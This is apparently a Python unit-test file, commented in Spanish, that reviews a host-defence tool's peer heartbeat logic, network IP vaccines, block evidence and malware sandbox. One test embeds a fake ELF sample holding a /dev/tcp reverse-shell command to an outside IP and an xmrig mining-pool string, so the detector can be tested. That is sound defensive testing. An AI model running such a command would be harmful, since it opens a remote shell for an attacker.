"""Revisión de código (pista Q, rc11) de peers.py, el canal «red» de vaccines.py y sandbox.analyze_isolated.
Defectos con su prueba en rojo (el arreglo es del centro) y cobertura que faltaba.

HZ#3  participate() carga el estado ANTES de beat() y al final lo vuelca encima con `cur.update(st)`: el
      `last_beat_try` que beat() acaba de guardar vuelve al valor viejo. Desde el segundo latido, due() siempre dice que
      toca: un latido por vuelta del guardián (el Worker los frena a uno cada 10 min: ≈ 18 veces las escrituras de D1
      previstas, una cada 3 h).
HZ#4  update_network() mete el ítem en `keep` antes de mirar si su IP es legítima aquí: una vacuna de la red ya
      aplicada cuya IP pasa a ser legítima en este host (la puerta de enlace, un origen aceptado) se salta pero sigue
      en `applied`, y findings() no vuelve a mirar los orígenes legítimos: sigue dando intel_ip (y bloqueando con
      --enforce) hasta que caduca.
Cobertura: ninguna prueba ejecutaba analyze_isolated de verdad (todas inyectan un `analyze` falso). Si el subproceso
      dejara de poder importar o escribiera un fichero (RLIMIT_FSIZE = 0 lo mata), todo saldría «unknown» en silencio y
      ningún jurado confirmaría por muestra.

Corre con:  python -m unittest tests.test_rev_rc11_peers
"""
import os

os.environ["ARX_LANG"] = "es"

import json  # noqa: E402
import shutil  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import unittest  # noqa: E402
import urllib.error  # noqa: E402
from datetime import datetime, timedelta, timezone  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx import consensus, ed25519, jury  # noqa: E402
from arx.modules import peers, sandbox, vaccines  # noqa: E402

NOW = 1_765_400_000.0
ATTACKER = "185.220.101.50"


def _key(i: int) -> tuple[bytes, str]:
    s = (i + 5000).to_bytes(4, "big") * 8
    return s, ed25519.public_key(s).hex()


class _Isolated(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)
        for k, sub in (("ARX_CONFIG_DIR", "cfg"), ("ARX_STATE_DIR", "state")):
            old = os.environ.get(k)
            os.environ[k] = os.path.join(self.tmp, sub)
            os.makedirs(os.environ[k], exist_ok=True)
            self.addCleanup(lambda k=k, old=old: os.environ.__setitem__(k, old) if old is not None
                            else os.environ.pop(k, None))


class BeatBookkeeping(_Isolated):
    """HZ#3: el latido se apunta y el siguiente espera sus 3 h."""

    def setUp(self):
        super().setUp()
        self.cfg = {"network": {"participate": True, "worker_url": "https://w.example/network/v1"}}
        self.beats = []

    def _post(self, url, body):
        if url.endswith("/beat"):
            self.beats.append(consensus.unseal(body, body["node"]))
        return 200, {"ok": True}

    @staticmethod
    def _no_panels(url):
        raise urllib.error.URLError("sin red")

    def _cycle(self, now):
        return peers.participate(self.cfg, post=self._post, fetch=self._no_panels, now=now,
                                 judge=lambda facts: {"verdict": "confirm"})

    def test_control_first_beat_is_recorded(self):
        self._cycle(NOW)
        self.assertEqual(peers._load().get("last_beat_try"), NOW)

    def test_second_beat_is_recorded(self):
        self._cycle(NOW)
        t2 = NOW + peers.BEAT_EVERY_S + 5
        self._cycle(t2)
        self.assertEqual(len(self.beats), 2)
        self.assertEqual(peers._load().get("last_beat_try"), t2, "el latido de beat() no debe pisarse")

    def test_no_third_beat_a_minute_later(self):
        self._cycle(NOW)
        t2 = NOW + peers.BEAT_EVERY_S + 5
        self._cycle(t2)
        self._cycle(t2 + 60)
        self.assertEqual(len(self.beats), 2, "un latido cada 3 h, no uno por vuelta")
        self.assertFalse(peers.due(self.cfg, t2 + 120))


class LegitAfterApply(_Isolated):
    """HZ#4: lo que ya es legítimo aquí deja de estar aplicado, aunque la red lo siga publicando."""

    def setUp(self):
        super().setUp()
        self.master_sec, self.master_pk = _key(90)
        self.net_sec, self.net_pk = _key(91)
        self.now = datetime.fromtimestamp(NOW, timezone.utc)
        self.pool, self.sec = [], {}
        for i in range(30):
            s, pk = _key(200 + i)
            self.sec[pk] = s
            self.pool.append({"node": pk, "x25519": f"{i:064x}", "asn": 100 + i, "country": f"C{i % 9}",
                              "prefix_h": f"p{i}"})
        self.serial = 0

    def _item(self, ip=ATTACKER, case="a"):
        cid = case * 64
        rnd, rnd_hex = jury.drand_round(int(NOW) - 7200), "b" * 64
        root = jury.pool_root(self.pool)
        reporter = {"node": "f" * 64, "asn": 1, "country": "ZZ", "prefix_h": "zz"}
        panel = [p["node"] for p in jury.draw(cid, rnd, rnd_hex, self.pool, reporter)]
        target = {"type": "ip", "value": ip}
        votes = []
        for k in panel[:5]:
            body = jury.vote_body("prod", cid, rnd, root, target, k, "confirm", ["auth_attempts"], [], "confirm",
                                  int(NOW) - 600)
            votes.append({"node": k, **consensus.seal(body, self.sec[k])})
        return {"ctx": "arx-network-item-v1", "net": "prod", "case_id": cid, "target": target, "kind": "origin",
                "expires": int(NOW) + 3 * 86400, "reporter": {"node": "f" * 64, "report_hash": "e" * 64},
                "draw": {"chain": jury.DRAND_CHAIN, "round": rnd, "randomness": rnd_hex, "pool_root": root,
                         "pool_size": len(self.pool), "n": 7, "need": 5}, "panel": panel, "votes": votes}

    def _package(self, items):
        self.serial += 1
        deleg = consensus.seal({"kind": "network-delegation", "net": "prod", "network_key": self.net_pk, "serial": 1,
                                "not_before": (self.now - timedelta(days=1)).isoformat(),
                                "not_after": (self.now + timedelta(days=20)).isoformat()}, self.master_sec)
        feed = consensus.seal({"kind": "network-feed", "net": "prod", "serial": self.serial,
                               "issued": self.now.isoformat(), "items": items}, self.net_sec)
        return json.dumps({"delegation": deleg, "feed": feed}).encode()

    def _update(self, raw, legit=()):
        with mock.patch.object(vaccines, "_legit_sources", lambda: (set(legit), [])):
            return vaccines.update_network(fetch=lambda url: raw, pubkey=self.master_pk, cfg={}, now=self.now)

    def test_control_applied_while_not_legitimate(self):
        out = self._update(self._package([self._item()]))
        self.assertEqual(out["applied"], ["net." + "a" * 16])

    def test_becoming_legitimate_here_takes_it_off(self):
        self._update(self._package([self._item()]))
        out = self._update(self._package([self._item()]), legit={ATTACKER})
        self.assertIn(ATTACKER, out["skipped_ips"])
        self.assertNotIn("net." + "a" * 16, vaccines._load()["applied"],
                         "una IP legítima aquí no debe seguir marcada por la red en este host")


class BlockedHereIsThatAddress(_Isolated):
    """HZ#5 (del arreglo de una nota de Q en 09f3ac0): «bloqueada aquí» es ESA dirección. Un bloqueo de red /24 se
    pone cuando varias de sus direcciones atacaron, y cada una ya tiene su bloqueo exacto (y sus incidentes cuentan
    como auth_attempts); contar el /24 entero da una señal que confirma a un vecino que nunca atacó este host."""

    NEIGHBOUR = "185.220.101.77"

    def _blocks(self, *revs):
        from arx.modules import response
        response._save_blocks([{"fp": f"{i:010x}", "kind": "auth_bruteforce", "detail": "x", "revert": rv,
                                "applied_at": "2025-12-10T00:00:00+00:00", "expires_at": None}
                               for i, rv in enumerate(revs)])

    def test_control_the_exact_address_counts(self):
        self._blocks({"tool": "nft_ip", "ip": self.NEIGHBOUR})
        self.assertEqual(peers.local_knowledge(self.NEIGHBOUR, NOW)["blocked_here"], 1)

    def test_what_someone_decided_to_block_is_not_what_this_host_saw(self):
        """Lo que bloqueó una persona, o la IA que opera, no confirma nada ante el jurado: ni siendo permanente."""
        from arx.modules import response
        for who in ("operator_block", "ai_block"):
            f = {"kind": "auth_bruteforce", "fp_key": f"{who}|{self.NEIGHBOUR}", "detail": "x"}
            rec = response._block_record(f, {"tool": "nft_ip", "ip": self.NEIGHBOUR}, None, response._now(), None, None)
            response._save_blocks([rec])
            response._add_permanent([rec])
            know = peers.local_knowledge(self.NEIGHBOUR, NOW)
            self.assertEqual((know["blocked_here"], know["flagged"]), (0, False), who)

    def test_a_neighbour_inside_a_blocked_network_does_not(self):
        self._blocks({"tool": "nft_net", "net": "185.220.101.0/24"})
        know = peers.local_knowledge(self.NEIGHBOUR, NOW)
        self.assertEqual((know["blocked_here"], know["flagged"]), (0, False),
                         "un /24 bloqueado no es evidencia propia contra cada dirección que contiene")


class IsolatedSandboxForReal(unittest.TestCase):
    """Cobertura: analyze_isolated de verdad, en su subproceso con límites (sin simularlo)."""

    MALICIOUS = (b"\x7fELF" + b"\x00" * 60 + b"/bin/sh -i >& /dev/tcp/185.220.101.5/4444 0>&1\x00"
                 + b"xmrig stratum+tcp://pool" + b"\x00" * 200)

    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)
        env = {"ARX_STATE_DIR": os.path.join(self.tmp, "s"), "ARX_CONFIG_DIR": os.path.join(self.tmp, "c")}
        for v in env.values():
            os.makedirs(v)
        p = mock.patch.dict(os.environ, env)
        p.start()
        self.addCleanup(p.stop)

    def test_a_malicious_sample_is_malicious_in_the_subprocess(self):
        out = sandbox.analyze_isolated(self.MALICIOUS)
        self.assertEqual(out["verdict"], "malicious", out)
        self.assertEqual(out, {**out, "verdict": sandbox.analyze_bytes(self.MALICIOUS)["verdict"]})

    def test_too_large_is_unknown_never_clean(self):
        self.assertEqual(sandbox.analyze_isolated(b"\x00" * (sandbox.MAX_BYTES_SAMPLE + 1))["verdict"], "unknown")

    def test_a_child_that_dies_is_unknown_never_clean(self):
        out = sandbox.analyze_isolated(self.MALICIOUS, timeout_s=0)
        self.assertEqual((out["ok"], out["verdict"]), (False, "unknown"))


if __name__ == "__main__":
    unittest.main()
